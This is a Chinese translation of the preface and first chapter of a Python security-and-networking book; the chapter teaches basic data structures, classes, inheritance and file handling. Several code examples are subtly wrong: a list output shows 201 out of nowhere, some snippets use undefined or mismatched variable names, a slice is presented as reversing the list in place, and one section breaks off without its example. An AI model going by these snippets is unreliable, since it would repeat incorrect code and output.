# 网络安全与Python：利用Python模块和工具保障网络与应用安全



# 前言

近年来，Python 开始获得广泛关注，其最新更新添加了大量可用于执行关键任务的包。本书的主要目标是全面介绍 Python 中用于网络和安全的技术与工具。通过本书，你将能够充分利用 Python 编程语言来测试你的网络和应用程序的安全性。

本书将首先带你了解与网络和安全相关的 Python 脚本和库。然后，你将深入核心网络任务，学习如何处理网络挑战。进一步地，本书将教你如何编写安全脚本来检测网络和网站中的漏洞。在本书结束时，你将学会如何利用 Python 包实现端点保护，以及如何从文档中提取元数据，还有如何编写取证和密码学脚本。

# 本书适合谁

本书非常适合网络工程师、系统管理员，或任何希望应对网络和安全挑战的安全专业人士。具有 Python 先前经验的安全研究人员和开发者将能从本书中获益最多。需要具备对通用编程结构和 Python 的基本理解。

# 本书涵盖的内容

*第 1 章，使用 Python 脚本*，向你介绍 Python 语言、面向对象编程、数据结构、异常、Python 开发的依赖管理以及开发环境。

*第 2 章，系统编程包*，教你关于系统编程的主要 Python 模块，涵盖的主题包括读写文件、线程、套接字、多线程和并发。

*第 3 章，套接字编程*，为你提供使用 socket 模块进行 Python 网络编程的一些基础知识。socket 模块提供了编写 TCP 和 UDP 客户端以及用于编写底层网络应用程序的服务器所需的所有必要组件。

*第 4 章，HTTP 编程和 Web 认证*，涵盖 HTTP 协议和主要 Python 模块，例如 urllib 标准库和 requests 模块，用于检索和操作 Web 内容。我们还涵盖了 HTTP 认证机制以及如何使用 requests 模块管理它们。最后，我们介绍了如何在 Web 应用程序中实现 OAuth 客户端和 JWT 令牌生成。

*第 5 章，分析网络流量和数据包嗅探*，涵盖使用 Python 通过 pcap 和 scapy 模块分析网络流量。这些模块提供了编写小型 Python 脚本以调查网络流量的能力。

*第 6 章，使用 OSINT 工具从服务器收集信息*，涵盖了我们可以在 Python 生态系统中找到的主要工具，用于使用**开源情报 (OSINT)** 工具从公开暴露的服务器中提取信息。我们将回顾诸如 Google Dorks、SpiderFoot、DnsRecon、DnsPython 以及其他使用 Python 应用模糊测试过程的工具。

*第 7 章，与 FTP、SFTP 和 SSH 服务器交互*，详细介绍了允许我们与 FTP、SFTP 和 SSH 服务器交互的 Python 模块，使用 ssh-audit 工具检查 SSH 服务器的安全性。此外，我们将学习如何实现一个用于连接 SSH 服务器的暴力破解工具。

*第 8 章，使用 Nmap 扫描器*，介绍了 Nmap 作为端口扫描器，并涵盖了如何使用 Python 和 Nmap 实现网络扫描，以收集有关网络、特定主机以及该主机上运行的服务的信息。此外，我们还介绍了如何使用 Nmap 脚本查找给定网络中的可能漏洞。

*第 9 章，与漏洞扫描器交互*，涵盖了 OpenVAS 和 OWASP ZAP 作为漏洞扫描器，并为你提供了用于报告服务器和 Web 应用程序中主要漏洞的工具。此外，我们还介绍了如何使用 python-gmv 和 owasp-zap 模块以编程方式从 Python 中使用它们。最后，我们介绍了如何使用 WriteHat 工具编写漏洞报告。

*第 10 章，与 Web 应用程序中的服务器漏洞交互*，涵盖了 Web 应用程序中的主要漏洞以及我们可以在 Python 生态系统中找到的用于发现 CMS Web 应用程序漏洞的工具，以及用于检测 SQL 漏洞的 sqlmap。关于服务器漏洞，我们详细介绍了如何检测 Tomcat 服务器中的漏洞。

*第 11 章，从漏洞数据库获取信息*，涵盖了如何从 CVE、NVD 和 vulners 数据库获取有关漏洞的信息。

*第 12 章，从文档、图像和浏览器中提取地理位置和元数据*，涵盖了我们在 Python 中用于提取有关 IP 地址地理位置信息、从图像和 PDF 文档中提取元数据以及识别网站所使用 Web 技术的主要模块。此外，我们还介绍了如何从 Chrome 和 Firefox 浏览器中提取元数据，以及与存储在 SQLite 数据库中的下载、Cookie 和历史记录数据相关的信息。

*第 13 章，用于暴力破解攻击的 Python 工具*，涵盖了我们在 Python 生态系统中用于暴力破解攻击的主要字典构建工具。我们涵盖了执行暴力破解攻击的过程，以及用于对 Web 应用程序和受密码保护的 ZIP 文件执行这些攻击的工具。

*第 14 章，密码学和代码混淆*，涵盖了我们在 Python 中用于加密和解密信息的主要模块，包括 pycryptome 和 cryptography。此外，我们还介绍了如何使用 secrets 和 hashlib 模块在 Python 中安全地生成密钥。最后，我们介绍了用于代码混淆的 Python 工具。

# 充分利用本书

你需要在本地机器上安装一个 Python 发行版，该机器应至少具有 4 GB 内存。此外，你需要 Python 3.10 版本，你可以将其全局安装在系统上，或使用虚拟环境来测试使用此版本的脚本。

| 本书涵盖的软件/硬件 | 操作系统要求 |
| --- | --- |
| Python 3.10 | Windows、macOS 和 Linux（任意） |

# 下载示例代码文件

本书的代码包托管在 GitHub 上，地址为 https://github.com/PacktPublishing/Python-for-Security-and-Networking。我们还提供了来自我们丰富的图书和视频目录的其他代码包，地址为 https://github.com/PacktPublishing/。请查看它们！

# 实战代码

本书的实战代码视频可在 (https://packt.link/Playlist_CodeinAction) 观看。

# 下载彩色图像

我们还提供了一个 PDF 文件，其中包含本书中使用的截图/图表的彩色图像。你可以在此处下载：https://packt.link/t85UI。

# 使用的约定

本书中使用了许多文本约定。

代码文本：表示文本中的代码词、数据库表名、文件夹名、文件名、文件扩展名、路径名、虚拟 URL、用户输入和 Twitter 句柄。例如：“这样，模块可以通过 `pip install pipreqs` 命令安装，也可以通过 GitHub 代码仓库使用 `python setup.py install` 命令安装。”

代码块设置如下：

```
import my_module
def main():
    my_module.test()
if __name__ == '__main__':
    main()
```

任何命令行输入或输出都写成如下形式：

```
$ pip -r requirements.txt
```

**粗体**：表示新术语、重要词语或你在屏幕上看到的词语。例如，菜单或对话框中的词语在文本中显示如下。例如：“从**管理**面板中选择**系统信息**。”

> 警告或重要说明如下所示。

> 提示和技巧如下所示。

# 联系我们

我们始终欢迎读者的反馈。

**一般反馈：** 请发送电子邮件至 feedback@packtpub.com，并在邮件主题中注明书名。如果你对本书的任何方面有疑问，请发送电子邮件至 questions@packtpub.com。

**勘误：** 虽然我们已尽一切努力确保内容的准确性，但错误仍会发生。如果你在本书中发现错误，我们将非常感激你向我们报告。请访问 http://www.packtpub.com/submit-errata，点击**提交勘误**，并填写表格。

**盗版：** 如果你在互联网上以任何形式发现我们作品的非法副本，我们将非常感激你提供其位置地址或网站名称。请通过 copyright@packtpub.com 与我们联系，并附上该材料的链接。

**如果你有兴趣成为作者：** 如果你有专长的主题，并且有兴趣撰写或参与一本书，请访问 http://authors.packtpub.com。

# 分享你的想法

*阅读完《Python for Security and Networking, Third Edition》后*，我们很想听听你的想法！请点击此处直接前往本书的亚马逊评论页面分享你的反馈。

你的评论对我们和技术社区都很重要，将帮助我们确保提供高质量的内容。

# 下载本书的免费 PDF 副本

感谢您购买本书！

您是否喜欢在旅途中阅读，但无法随身携带纸质书籍？
您购买的电子书是否与您选择的设备不兼容？

别担心，现在每本 Packt 图书都提供免费的无 DRM PDF 版本。

随时随地，在任何设备上阅读。直接从您喜爱的技术书籍中搜索、复制和粘贴代码到您的应用程序中。

好处还不止于此。您可以获得独家访问权限，享受折扣、新闻通讯以及每日发送到您邮箱的精彩免费内容。

按照以下简单步骤获取福利：

1. 扫描二维码或访问以下链接：

    https://packt.link/free-ebook/9781837637553

2. 提交您的购买凭证。
3. 就这样！我们将直接将您的免费 PDF 和其他福利发送到您的邮箱。

![](img/94718076aff7986b25e38f5571b77c9e_26_0.png)

# 第 1 部分

## Python 环境与系统编程工具

在本部分中，您将学习 Python 编程的基础知识，包括开发环境和编写脚本所需遵循的方法论。此外，了解用于安全和系统编程任务的主要模块和包也很重要，例如读写文件，以及使用线程、套接字、多线程和并发。

本书的这一部分包含以下章节：

- 第 1 章，使用 Python 脚本
- 第 2 章，系统编程包

# 1

## 使用 Python 脚本

Python 是一种易于读写的面向对象编程语言。该语言非常适合安全专业人员，因为它允许快速开发测试以及可重用的对象以供将来使用。

在本章中，我们将解释数据结构和集合，如列表、字典、元组和迭代器。我们将回顾如何使用函数、类、对象、文件和异常管理。我们还将学习如何使用模块、管理依赖项和虚拟环境。最后，我们将回顾用于 Python 脚本开发的开发环境，如 Python IDLE 或 PyCharm。

本章将涵盖以下主题：

- 了解 Python 中的数据结构和集合
- 在 Python 中使用函数、类和对象
- 在 Python 中处理文件
- 了解并理解 Python 中的异常管理
- Python 模块和包
- 管理依赖项和虚拟环境
- Python 脚本开发环境

## 技术要求

在开始阅读本书之前，您应该了解 Python 编程的基础知识，包括其基本语法、变量类型、数据类型、元组、列表、字典、函数、字符串和方法。

我们将使用 Python 3.10 版本，可从 https://www.python.org/downloads 获取。

本章的示例和源代码可在 GitHub 仓库中找到：https://github.com/PacktPublishing/Python-for-Security-and-Networking。

查看以下视频以查看实际代码：https://packt.link/Chapter01。

## 了解 Python 中的数据结构和集合

在本节中，我们将回顾不同类型的数据结构，包括列表、元组和字典。我们将看到管理这些数据结构的方法和操作，以及回顾主要用例的实际示例。

### Python 列表

Python 中的**列表**等同于 C 和 C++ 等编程语言中的动态向量等结构。我们可以通过将元素括在一对方括号中并用逗号分隔来表示字面量。列表的第一个元素索引为 0。

Python 中的列表用于存储相同或不同类型的相关项目集合。此外，列表是一种可变数据结构，允许在创建后修改列表内容。

要在 Python 中创建列表，只需将逗号分隔的元素序列括在方括号 [ ] 中即可。例如，创建一个包含响应代码的列表可以这样做：

```
>>> responses = [200,400,403,500]
```

索引用于访问列表的元素。索引是一个整数，表示元素在列表中的位置。列表的第一个元素始终从索引 0 开始。

```
>>> responses[0]
200
>>> responses[1]
400
```

如果尝试访问超出列表范围的索引，解释器将抛出 IndexError 异常。类似地，如果使用非整数索引，将抛出 TypeError 异常：

```
>>> responses[4]
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
IndexError: list index out of range
```

考虑以下示例：程序员可以使用 append() 方法通过添加对象来创建列表，打印对象，然后在再次打印之前对其进行排序。我们在以下示例中描述了一个协议列表，并使用了 Python 列表的关键方法，如 add、index 和 remove：

```
>>> protocolList = []
>>> protocolList.append("FTP")
>>> protocolList.append("SSH")
>>> protocolList.append("SMTP")
>>> protocolList.append("HTTP")
>>> print(protocolList)
['FTP', 'SSH', 'SMTP', 'HTTP']
>>> protocolList.sort()
>>> print(protocolList)
['FTP', 'HTTP', 'SMTP', 'SSH']
>>> type(protocolList)
<type 'list'>
>>> len(protocolList)
4
```

要访问特定位置，我们可以使用 index() 方法，要删除元素，我们可以使用 remove() 方法：

```
>>> position = protocolList.index('SSH')
>>> print("SSH position"+str(position))
SSH position 3
>>> protocolList.remove("SSH")
>>> print(protocolList)
['FTP', 'HTTP', 'SMTP']
>>> count = len(protocolList)
>>> print("Protocol elements "+str(count))
Protocol elements 3
```

要打印整个协议列表，请使用以下指令。这将遍历所有元素并打印它们：

```
>>> for protocol in protocolList:
...     print(protocol)
...
FTP
HTTP
SMTP
```

列表还提供了有助于操作其中值的方法，允许我们在其中存储多个变量，并提供了一种在 Python 中对对象数组进行排序的更好方法。这些是管理列表的常用技术：

- .append(value)：在列表末尾追加一个元素
- .count('x')：获取列表中 'x' 元素的数量
- .index('x')：返回 'x' 在列表中的索引
- .insert('y','x')：在位置 'y' 插入 'x'
- .pop()：返回最后一个元素并将其从列表中移除
- .remove('x')：从列表中移除第一个 'x'
- .reverse()：反转列表中的元素
- .sort()：按升序对列表进行排序

索引运算符允许访问元素，语法上通过在列表后添加其索引（括号内）来表示，即 list [index]。您可以使用括号内的索引更改列表中选定元素的值：

```
protocolList [4] = 'SSH'
print("New list content: ", protocols)
```

此外，您可以将特定位置的值复制到列表中的另一个位置：

```
protocolList [1] = protocolList [4]
print("New list content:", protocols)
```

括号内选择列表一个元素的值称为索引，而从列表中选择元素的操作称为索引。

### 向列表添加元素

列表是可修改的可变序列，这意味着可以添加、更新或删除项目。要添加一个或多个元素，我们可以使用 extend() 方法。此外，我们可以使用 insert() 方法在特定索引位置插入元素。我们可以通过以下方法向列表添加元素：

- list.append(value)：此方法允许在列表末尾插入一个元素。它接受其参数的值并将其放在拥有该方法的列表末尾。然后列表的长度增加一。
- list.extend(values)：此方法允许在列表末尾插入多个元素。
- list.insert(location, value)：insert() 方法更智能一些，因为它可以在列表中的任何位置添加新元素，而不仅仅是在末尾。它首先接受要插入元素的所需位置，然后是要插入的元素。

在以下示例中，我们使用这些方法向响应代码列表添加元素。

```
>>> responses.append(503)
>>> responses
[200, 400, 403, 500, 503]
>>> responses.extend([504,505])
>>> responses
[200, 400, 403, 500, 503, 504, 505]
>>> responses.insert(6,300)
>>> responses
[201, 400, 403, 500, 503, 504, 300, 505]
```

### 反转列表

我们在列表中执行的另一个有趣操作是通过 reverse() 方法以相反方式获取列表中的元素：

```
>>> protocollist.reverse()
>>> print(protocollist)
['SMTP', 'HTTP', 'FTP']
```

执行相同操作的另一种方法是使用 -1 索引。这种快速简便的技术展示了如何以相反顺序访问列表的所有元素：

```
>>> protocollist[::-1]
>>> print(protocollist)
['SMTP', 'HTTP', 'FTP']
```

## 在列表中搜索元素

在此示例中，我们可以看到在列表中查找给定元素位置的代码。我们使用 `range` 函数获取 `protocolList` 中的元素，并将每个元素与要查找的元素进行比较。当两个元素相等时，我们中断循环并返回该元素。要确定一个元素是否包含在列表中，可以使用成员运算符 `in`。

```
>>> 'HTTPS' in protocolList
False
>>> 'HTTP' in protocolList
True
```

你可以在 `search_element_list.py` 文件中找到以下代码：

```
protocolList = ["FTP", "HTTP", "SNMP", "SSH"]
element_to_find = "SSH"
for i in range(len(protocolList)):
    if element_to_find in protocolList[i]:
        print("Element found at index", i)
        break
```

现在你已经知道如何在列表中添加、反转和搜索元素，让我们继续学习 Python 中的元组。

## Python 元组

与列表类似，Python 中的元组类是一种可以存储不同类型元素的数据结构。与列表和 `range` 类一样，它是 Python 中的序列类型之一，其特殊性在于它们是不可变的。这意味着其内容在创建后无法修改。

通常，在 Python 中创建元组，只需定义一个由逗号分隔的元素序列。使用索引来访问元组的元素。索引是一个整数，表示元素在元组中的位置。元组的第一个元素始终从索引 0 开始。

```
>>> tuple=("FTP", "SSH", "HTTP", "SNMP")
>>> tuple[0]
'FTP'
```

如果尝试访问超出元组范围的索引，解释器将抛出 `IndexError` 异常。类似地，如果使用非整数的索引，将抛出 `TypeError` 异常：

```
>>> tuple[5]
Traceback (most recent call last):
  File "<input>", line 1, in <module>
IndexError: tuple index out of range
```

与列表和所有序列类型一样，允许使用负索引来访问元组的元素。在这种情况下，索引 -1 指的是序列的最后一个元素，-2 指的是倒数第二个，依此类推：

```
>>> tuple[-1]
'SNMP'
>>> tuple[-2]
'HTTP'
```

当尝试修改元组时，我们会看到如何得到错误，因为元组是不可变对象：

```
>>> tuple[0]="FTP"
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
TypeError: 'tuple' object does not support item assignment
```

现在你已经知道使用 Python 的基本数据结构，让我们继续学习 Python 字典，以便以键值格式组织信息。

## Python 字典

**Python 字典**数据结构可能是整个语言中最重要的，它允许我们将值与键关联起来。Python 的 `dict` 类是一种映射类型，将键映射到值。与序列类型（列表、元组、范围或字符串）通过数字索引进行索引不同，字典通过键进行索引。在字典的主要特征中，我们可以强调：

- 它是一种可变类型，即其内容在创建后可以修改。
- 它是一种保留键值对插入顺序的类型。

在 Python 中，有多种创建字典的方法。最简单的方法是将一系列由逗号分隔的 `key:value` 对括在花括号 `{}` 中。在此示例中，我们将服务名称定义为键，端口号定义为值。

```
>>> services = {"FTP":21, "SSH":22, "SMTP":25, "HTTP":80}
```

另一种创建字典的方法是使用 `dict` 类：

```
>>> dict(services)
{'FTP': 21, 'SSH': 22, 'SMTP': 25, 'HTTP': 80}
>>> type(services)
<class 'dict'>
```

访问字典的元素是这种数据类型存在的主要操作之一。通过键索引来访问值。为此，只需将键括在方括号中。如果键不存在，将抛出 `KeyError` 异常。

```
>>> services['FTP']
21
```

`dict` 类还提供了 `get(key[, default value])` 方法。此方法返回与作为第一个参数使用的键相对应的值。如果键不存在，它不会抛出任何错误，而是默认返回第二个参数。如果未提供此参数，则返回值 `None`。

```
>>> services.get('SSH')
22
```

如果键不存在，它不会抛出任何错误，而是默认返回第二个参数。

```
>>> services.get('gopher', "service not found")
'service not found'
```

如果未提供此参数，则返回值 `None`。

```
>>> type(services.get('gopher'))
<class 'NoneType'>
```

使用 `update` 方法，我们可以将两个不同的字典合并为一个。此外，`update` 方法将合并冲突的现有元素：

```
>>> services = {"FTP":21, "SSH":22, "SMTP":25, "HTTP":80}
>>> services2 = {"FTP":21, "SSH":22, "SMTP":25, "LDAP":389}
>>> services.update(services2)
>>> services
{'FTP': 21, 'SSH': 22, 'SMTP': 25, 'HTTP': 80, 'LDAP': 389}
```

第一个值是键，第二个是键值。我们可以使用任何不可变的值作为键。我们可以使用数字、序列、布尔值或元组，但不能使用列表或字典，因为它们是可变的。

字典与列表或元组的主要区别在于，字典中包含的值是通过其名称而不是索引来访问的。你也可以使用此运算符重新赋值，就像在列表和元组中一样：

```
>>> services["HTTP"] = 8080
>>> services
{'FTP': 21, 'SSH': 22, 'SMTP': 25, 'HTTP': 8080, 'LDAP': 389}
```

这意味着字典是一组键值对，具有以下条件：

- **每个键必须是唯一的：** 这意味着不可能有多个相同值的键。
- **一个键可以是** 数字或字符串。
- **字典不是列表：** 列表包含一组编号的值，而字典保存值对。
- **`len()` 函数：** 这适用于字典，并返回字典中键值元素的数量。

> **重要说明**
在 Python 3.10 中，字典默认已成为有序集合。

`dict` 类实现了三个方法，因为它们返回可迭代的数据类型，称为视图对象。这些对象提供了字典中包含的 `dict_values` 类型的键和值的视图，如果字典发生变化，这些对象会立即更新。这些方法如下：

- `items()`：返回字典中 `(key, value)` 对的视图。
- `keys()`：返回字典中键的视图。
- `values()`：返回字典中值的视图。

```
>>> services.items()
dict_items([('FTP', 21), ('SSH', 22), ('SMTP', 25), ('HTTP', 8080), ('LDAP', 389)])
>>> services.keys()
dict_keys(['FTP', 'SSH', 'SMTP', 'HTTP', 'LDAP'])
>>> services.values()
dict_values([21, 22, 25, 8080, 389])
```

你可能想要遍历字典并使用 `for` 循环提取并显示所有键值对：

```
>>> for key,value in services.items():
...     print(key,value)
...
FTP 21
SSH 22
SMTP 25
HTTP 8080
LDAP 389
```

`dict` 类是可变的，因此在创建此类型的对象后，可以添加、修改和/或删除元素。要向现有字典添加新项，请使用赋值运算符 `=`。运算符左侧是带有新键（括在方括号 `[ ]` 中）的字典对象，右侧是与该键关联的值。

```
>>> services['HTTPS'] = 443
>>> services
{'FTP': 21, 'SSH': 22, 'SMTP': 25, 'HTTP': 8080, 'LDAP': 389, 'HTTPS': 443}
```

现在你已经知道使用 Python 的主要数据结构，让我们继续学习如何使用函数和类来构建我们的 Python 代码。

## 在 Python 中从字典中删除项

在 Python 中，有多种方法可以从字典中删除元素。它们如下：

- `pop(key [, default value])`：如果键在字典中，则删除该元素并返回其值；如果不在，则返回默认值。如果未提供默认值且键不在字典中，则会引发 `KeyError` 异常。
- `popitem()`：从字典中删除最后一个 `key:value` 对并返回它。如果字典为空，则会引发 `KeyError` 异常。
- `del d[key]`：删除 `key:value` 对。如果键不存在，则会抛出 `KeyError` 异常。
- `clear()`：清除字典中所有的 `key:value` 对。

在以下说明中，我们使用上述方法删除 `services` 字典的元素：

## 在Python中使用函数、类和对象

本节，我们将回顾Python脚本中的函数、类和对象。我们将回顾一些在脚本代码中声明和使用的示例。

## Python函数

**函数**是一段在调用时执行特定任务的代码块。你可以使用函数使你的代码可重用、组织得更好、更易读。函数可以有参数和返回值。Python中至少有四种基本类型的函数：

- **内置函数**：这些是Python不可或缺的一部分。你可以在 https://docs.python.org/3/library/functions.html 查看Python内置函数的完整列表。
- **来自预安装模块的函数。**
- **用户定义函数**：这些由开发者在自己的代码中编写，并在Python中自由使用。
- **lambda函数**：这允许我们创建使用表达式构建的匿名函数，例如 `product = lambda x,y : x * y`，其中 `lambda` 是Python关键字，`x` 和 `y` 是函数参数。

在Python中，函数包含可重用的代码块。这允许开发者编写一个代码块来执行单一操作。虽然Python提供了多种内置功能，但开发者也可以构建用户定义的功能。

Python函数使用 `def` 关键字定义，后跟函数名，然后是函数参数。函数体由要执行的Python语句组成。你可以在函数末尾选择返回一个值给函数调用者，或者如果不指定返回值，它将默认返回 **None** 值。

例如，我们可以定义一个函数，如果在字典中找到项目值则返回 `True`，否则返回 `False`。你可以在 `my_function.py` 文件中找到以下代码：

```python
def contains(dictionary, item):
    for key, value in dictionary.items():
        if value == item:
            return True
    return False

dictionary = {1:100, 2:200, 3:300}
print(contains(dictionary, 200))
print(contains(dictionary, 300))
print(contains(dictionary, 350))
```

有两个重要因素使参数变得特殊：

- 参数仅存在于定义它们的函数内部，并且唯一可以指定参数的地方是在 `def` 语句的一对括号之间。
- 在函数调用时通过指定相应的实参来为参数赋值。

## Python类

Python是一种面向对象的语言，允许你从描述中创建类并实例化它们。在类内部指定的函数是实例方法，也称为成员函数。

Python构建对象的方式是通过 `class` 关键字。一个Python对象是方法、变量和属性的集合。可以使用相同的类描述生成许多对象。这是一个简单的协议对象定义示例。

你可以在 `protocol.py` 文件中找到以下代码：

```python
class Protocol(object):
    def __init__(self, name, number, description):
        self.name = name
        self.number = number
        self.description = description
    def getProtocolInfo(self):
        return self.name+ " "+str(self.number)+ " "+self.description
```

`__init__` 方法是一个特殊方法，它充当构造函数方法来执行必要的初始化操作。该方法的第一个参数是一个特殊关键字，我们使用 `self` 标识符来引用当前对象。`self` 关键字是对对象本身的引用，并提供了一种让其属性和方法访问它的方式。

> 构造函数方法必须提供 `self` 参数，并且可以有比 `self` 更多的参数；如果发生这种情况，使用类名创建对象的方式必须反映 `__init__` 的定义。此方法用于设置对象，换句话说，就是正确初始化其内部状态。这个参数相当于在C++或Java等语言中可以找到的指针。

对象是分配给特定类的一组要求和特性。类形成一个层次结构，这意味着属于特定类的对象同时属于所有超类。

要构建一个对象，编写类名，后跟括号中所需的任何参数。这些是将传递给 `__init__` 方法的参数，这是在类实例化时调用的过程：

```python
>>> https_protocol = Protocol("HTTPS", 443, "Hypertext Transfer Protocol Secure")
```

现在我们已经创建了对象，我们可以通过 `object.attribute` 和 `object.method()` 语法访问其属性和方法：

```python
>>> protocol_http.getProtocolInfo()
HTTPS 443 Hypertext Transfer Protocol Secure
```

总之，面向对象编程是定义和扩展类的艺术。类是现实世界中非常特定部分的模型，反映了现实世界中发现的属性和方法。新类可以添加新的属性和新的方法，因此在特定应用中可能更有用。

## Python继承

在前面的代码中，我们可以看到一个名为 `__init__` 的方法，它代表类构造函数。如果一个类有构造函数，当该类的对象被实例化时，它会自动且隐式地被调用。此方法允许我们在创建类的对象时初始化对象的内部状态。

Python继承是面向对象编程语言中的一个重要概念。此特性意味着创建一个新类，该类继承父类的所有功能，并允许新类为基础功能添加额外功能。

在面向对象术语中，当类“Y”继承类“X”时，“X”被称为超类或基类，“Y”被称为子类或派生类。另一个需要记住的事实是，只有非私有的字段和方法才能被派生类访问。私有字段和方法只能由类本身访问。

**单继承**发生在子类继承单个父类的属性和方法时。以下是Python中简单继承的一个示例，其中我们有一个基类和一个从父类继承的子类。注意两个类中都存在 `__init__` 方法，它允许你将类的属性初始化为对象构造函数。

你可以在 `Inheritance_simple.py` 文件中找到以下代码。

```python
class BaseClass:
    def __init__(self, property):
        self.property = property
    def message(self):
        print('Welcome to Base Class')
    def message_base_class(self):
        print('This is a message from Base Class')

class ChildClass(BaseClass):
    def __init__(self, property):
        BaseClass.__init__(self, property)
    def message(self):
        print('Welcome to ChildClass')
        print('This is inherited from BaseClass')
```

在我们的主程序中，我们声明了两个对象，每个类一个，并调用每个类中定义的方法。此外，利用继承特性，我们使用子类的对象调用父类的方法。

```python
if __name__ == '__main__':
    base_obj = BaseClass('property')
    base_obj.message()
    child_obj = ChildClass('property')
    child_obj.message()
    child_obj.message_base_class()
```

两个内置函数 `isinstance()` 和 `issubclass()` 用于检查继承。我们可以用来检查一个类是否是另一个类的子类的方法之一是通过 `issubclass()` 方法。此方法允许我们检查子类是否是超类的子类，并根据结果返回布尔值 `True` 或 `False`。

```python
>>> print(issubclass(ChildClass, BaseClass))
True
>>> print(issubclass(BaseClass, ChildClass))
False
```

同样，`isinstance()` 方法允许你检查一个对象是否是某个类的实例。如果对象是作为第二个参数传递的类的实例，此方法返回 `True`。此特殊方法的语法是 `isinstance(Object, Class)`。

```python
>>> print(isinstance(base_obj, BaseClass))
True
>>> print(isinstance(child_obj, ChildClass))
True
>>> print(isinstance(child_obj, BaseClass))
True
```

多重继承发生在子类从多个父类继承属性和方法时。在创建子类时，我们可以用逗号分隔两个主要类。在下面的示例中，我们正在实现多重继承，其中子类从 `MainClass` 和 `MainClass2` 类继承。

你可以在 `Inheritance_multiple.py` 文件中找到以下代码。

```python
class MainClass:
    def message_main(self):
        print('Welcome to Main Class')
class MainClass2:
    def message_main2(self):
        print('Welcome to Main Class2')
class ChildClass(MainClass, MainClass2):
    def message(self):
        print('Welcome to ChildClass')
        print('This is inherited from MainClass and MainClass2')
```

我们的主程序创建了一个 `Child` 类的对象，通过这个对象，我们可以访问父类的两个方法。

```python
if __name__ == '__main__':
    child_obj = ChildClass()
    child_obj.message()
    child_obj.message_main()
    child_obj.message_main2()
```

Python 还支持多级继承，这允许子类在其下层再进行继承。这意味着基类是所有子类的父类，继承关系从父类传递到子类。通过这种方式，子类可以访问父类的属性和方法，但父类不能访问子类的属性。

在下面的例子中，我们实现了多级继承，其中子类继承自 `MainClass`，并且我们通过 `ChildDerived` 类添加了另一级继承，该类继承自 `Child` 类。你可以在 `Inheritance_multilevel.py` 文件中找到以下代码。

```python
class MainClass:
    def message_main(self):
        print('Welcome to Main Class')
class Child(MainClass):
    def message_child(self):
        print('Welcome to Child Class')
        print('This is inherited from Main')
class ChildDerived(Child):
    def message_derived(self):
        print('Welcome to Derived Class')
        print('This is inherited from Child')
```

在前面的代码中，我们首先创建了一个主类，然后创建了一个继承自 `Main` 的子类，并创建了另一个从该子类派生的类。我们看到 `child_derived_obj` 对象是继承层次结构中每个类的实例。在多级继承中，基类和派生类的特征被继承到新的派生类中。在我们的主程序中，我们声明了一个 `child-derived` 对象，并调用了每个类中定义的方法。

```python
if __name__ == '__main__':
    child_derived_obj = ChildDerived()
    child_derived_obj.message_main()
    child_derived_obj.message_child()
    child_derived_obj.message_derived()
    print(issubclass(ChildDerived, Child))
    print(issubclass(ChildDerived, MainClass))
    print(issubclass(Child, MainClass))
    print(issubclass(MainClass, ChildDerived))
    print(isinstance(child_derived_obj, Child))
    print(isinstance(child_derived_obj, MainClass))
    print(isinstance(child_derived_obj, ChildDerived))
```

执行前面的脚本时，我们可以看到从 `ChildDerived` 类中，我们可以调用 `Child` 和 `Main` 类的方法。此外，通过 `issubclass()` 和 `isinstance()` 方法，我们可以检查 `child_derived_obj` 对象是否是管理层次结构中更高层类的子类和实例。

## Python 继承的优势

主要优势之一是代码复用，它允许我们在类之间建立关系，避免了重新声明某些方法或属性的需要。

类允许我们在一组抽象定义的属性和方法之上构建对象。而继承的能力将允许我们通过从其他类继承多个属性和方法，以及更具体地控制单个类的相同属性和方法，来创建更大、功能更强的子类。

以下是在 Python 面向对象编程中使用继承的一些好处：

- Python 继承提供了代码的可重用性、可读性和可扩展性。
- 减少代码重复。你可以在父类中定义所有子类都可以访问的方法和属性。
- 通过将代码划分为多个类，识别应用程序中的错误变得更容易。

## 在 Python 中处理文件

处理文件时，能够在文件系统中导航、确定文件类型以及以操作系统提供的不同模式打开文件非常重要。

## 在 Python 中读写文件

现在我们将回顾读写文件的方法。这些是我们可以在文件对象上用于不同操作的方法：

- `file.open(name_file, mode)`：以特定模式打开一个文件。
- `file.write(string)`：将一个字符串写入文件。
- `file.read([bufsize])`：从文件中读取最多 `bufsize` 个字节。如果在没有缓冲区大小选项的情况下运行，它将读取整个文件。
- `file.readline([bufsize])`：从文件中读取一行。
- `file.close()`：关闭文件并销毁文件对象。

`open()` 函数通常与两个参数（我们要处理的文件和访问模式）一起使用，它返回一个文件类型的对象。当使用 `open()` 函数以某种访问模式打开文件时，会返回一个文件对象。

打开模式可以是 `r`（读取）、`w`（写入）和 `a`（追加）。我们可以根据文件类型将前面的模式与其他模式组合使用。我们还可以使用 `b`（二进制）、`t`（文本）和 `+`（打开读写）模式。例如，你可以在选项中添加 `+`，这允许使用同一个对象进行读/写操作：

```python
>>> f = open("file.txt", "w")
>>> type(f)
<class '_io.TextIOWrapper'>
>>> f.close()
```

可以访问文件对象的以下属性：

- `closed`：如果文件已关闭，则返回 `True`。否则，返回 `False`。
- `mode`：返回打开模式。
- `name`：返回文件名。
- `encoding`：返回文本文件的字符编码。

在下面的例子中，我们使用这些属性来获取文件信息。

你可以在 `read_file_properties.py` 文件中找到以下代码。

```python
file_descriptor = open("read_file_properties.py", "r+")
print("Content: " + file_descriptor.read())
print("Name: " + file_descriptor.name)
print("Mode: " + file_descriptor.mode)
print("Encoding: " + str(file_descriptor.encoding))
file_descriptor.close()
```

读取文件时，`readlines()` 方法读取文件的所有行并将它们连接成一个列表序列。如果你想一次读取整个文件，这个方法非常有用：

```python
>>> allLines = file.readlines()
```

另一种方法是逐行读取文件，为此我们可以使用 `readline()` 方法。这样，如果我们想逐行读取文件的所有行，可以将文件对象用作迭代器：

```python
>>> with open("file.txt", "r") as file:
...     for line in file:
...         print(line)
```

在下面的例子中，我们使用 `readlines()` 方法来处理文件并获取该文件的行数和字符数。

你可以在 `count_lines_chars.py` 文件中找到以下代码。

```python
try:
    countlines = countchars = 0
    file = open('count_lines_chars.py', 'r')
    lines = file.readlines()
    for line in lines:
        countlines += 1
        for char in line:
            countchars += 1
    file.close()
    print("Characters in file:", countchars)
    print("Lines in file:", countlines)
except IOError as error:
    print("I/O error occurred:", str(error))
```

如果我们读取的文件不在同一目录中，那么它将抛出一个 I/O 异常，并显示以下错误消息：

```
I/O error occurred: [Errno 2] No such file or directory: 'newfile.txt'
```

